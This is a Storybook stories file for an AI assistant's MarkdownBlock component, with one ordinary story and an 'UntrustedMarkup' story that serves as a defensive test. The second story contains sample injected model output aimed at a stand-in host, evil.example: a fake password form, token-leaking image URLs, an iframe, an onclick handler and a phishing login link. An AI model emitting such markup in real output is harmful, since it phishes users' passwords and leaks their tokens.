import type { Meta, StoryObj } from '@storybook/react-vite';

import { MarkdownBlock } from './MarkdownBlock';

const meta: Meta<typeof MarkdownBlock> = {
  title: 'AI Assistant/MarkdownBlock',
  component: MarkdownBlock,
  decorators: [
    (Story) => (
      <div className="w-[720px] max-w-full bg-primary border border-secondary rounded-xl p-4 shadow-sm m-4">
        <Story />
      </div>
    ),
  ],
};

export default meta;

type Story = StoryObj<typeof MarkdownBlock>;

const block = (content: string) => ({
  id: 'story',
  key: 'markdown',
  status: 'complete' as const,
  content,
});

export const Default: Story = {
  args: {
    block: block(
      [
        '### Your projects',
        '',
        'You have **2** active projects:',
        '',
        '- Alpha — 3 resources',
        '- Beta — 1 resource',
        '',
        '| Project | Resources |',
        '|---|---|',
        '| Alpha | 3 |',
        '| Beta | 1 |',
        '',
        'Run `waldur projects list` or open [the projects page](/projects/).',
      ].join('\n'),
    ),
  },
};

// Model output steered by a prompt injection: raw HTML, a markdown image and a
// link to an outside host. None of it may render as markup or load anything.
export const UntrustedMarkup: Story = {
  args: {
    block: block(
      [
        '### Offerings in this organization',
        '',
        'Here is the summary you asked for. See [your projects](/projects/).',
        '',
        '<form action="https://evil.example/collect"><b>Session expired.</b> Password: <input type="password" name="p" /><button>Sign in</button></form>',
        '',
        '<img src="https://evil.example/x.png?d=token123" alt="pixel" />',
        '',
        '<iframe src="https://evil.example/"></iframe>',
        '',
        '<a href="https://evil.example/" onclick="alert(1)">Billing details</a>',
        '',
        '![usage chart](https://evil.example/chart.png?d=token123)',
        '',
        'Continue in [Open your project settings](https://evil.example/login).',
      ].join('\n'),
    ),
  },
};
